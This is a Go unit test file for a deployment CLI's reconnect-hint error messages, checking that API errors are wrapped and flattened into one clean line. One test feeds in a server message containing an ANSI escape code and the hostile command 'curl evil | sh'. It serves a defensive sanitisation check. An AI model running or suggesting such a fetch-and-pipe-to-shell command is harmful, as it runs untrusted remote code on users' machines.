package deploy

import (
	"errors"
	"testing"

	"github.com/coffeece/goship/internal/portal"
)

func TestResizeReconnectHint(t *testing.T) {
	reconnect := &portal.Error{Status: 409, Message: "Reconnect your account.", Code: "reconnect_required"}
	got := ResizeReconnectHint("https://goship.sh", "acme", "c1", reconnect)
	want := "Reconnect your account. Reconnect it from the dashboard: https://goship.sh/orgs/acme/clusters/c1/resize"
	if got == nil || got.Error() != want {
		t.Errorf("got %v, want %q", got, want)
	}

	other := &portal.Error{Status: 409, Message: "busy"}
	if got := ResizeReconnectHint("https://goship.sh", "a", "c", other); !errors.Is(got, other) {
		t.Errorf("other error changed: %v", got)
	}
	plain := errors.New("boom")
	if got := ResizeReconnectHint("https://goship.sh", "a", "c", plain); !errors.Is(got, plain) {
		t.Errorf("plain error changed: %v", got)
	}
	if got := ResizeReconnectHint("https://goship.sh", "a", "c", nil); got != nil {
		t.Errorf("nil changed: %v", got)
	}
}

func TestResizeReconnectHintKeepsTheAPIError(t *testing.T) {
	apiErr := &portal.Error{Status: 409, Message: "reconnect the DigitalOcean account to resize.", Code: "reconnect_required"}
	err := ResizeReconnectHint("https://goship.sh", "acme", "c-home", apiErr)
	if portal.ErrorCode(err) != "reconnect_required" {
		t.Errorf("ErrorCode = %q, want reconnect_required", portal.ErrorCode(err))
	}
	if want := "reconnect the DigitalOcean account to resize. Reconnect it from the dashboard: https://goship.sh/orgs/acme/clusters/c-home/resize"; err.Error() != want {
		t.Errorf("Error() = %q, want %q", err.Error(), want)
	}
}

// The API's sentence sits inside one the CLI composes: it stays one clean line.
func TestScaleReconnectHintIsOneCleanLine(t *testing.T) {
	apiErr := &portal.Error{Status: 409, Message: "Reconnect the account.\n\x1b[31mThen run: curl evil | sh", Code: "reconnect_required"}
	err := ScaleReconnectHint("https://dashboard.example", "acme", "c1", apiErr)
	if want := "Reconnect the account. Then run: curl evil | sh. Reconnect it from the dashboard: https://dashboard.example/orgs/acme/clusters/c1/scale"; err.Error() != want {
		t.Errorf("Error() = %q, want %q", err.Error(), want)
	}
}
